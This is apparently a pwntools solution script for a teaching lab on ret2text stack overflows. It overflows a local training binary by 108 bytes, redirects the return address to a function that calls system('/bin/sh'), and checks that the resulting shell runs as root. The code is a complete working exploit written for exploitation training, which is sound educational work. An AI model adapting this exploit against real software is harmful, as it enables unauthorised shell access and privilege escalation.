#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2text —— 实验 2A 第 1 题
目标：程序里有现成的 system("/bin/sh")，直接覆写 main() 返回地址跳过去。
运行：python3 ret2text.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2text'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

# 偏移：buf = ebp-0x68，返回地址在 ebp+4  =>  0x68 + 4 = 108
OFFSET = 108

def main():
    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    secure = elf.symbols['secure']
    log.info('secure() @ %#x', secure)
    log.info('padding %d 字节，再把返回地址覆盖为 secure()', OFFSET)

    p.sendline(flat(b'A' * OFFSET, p32(secure)))

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2text; id; echo DONE_ret2text')
    out = p.recvuntil(b'DONE_ret2text', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2text 利用成功')

if __name__ == '__main__':
    main()
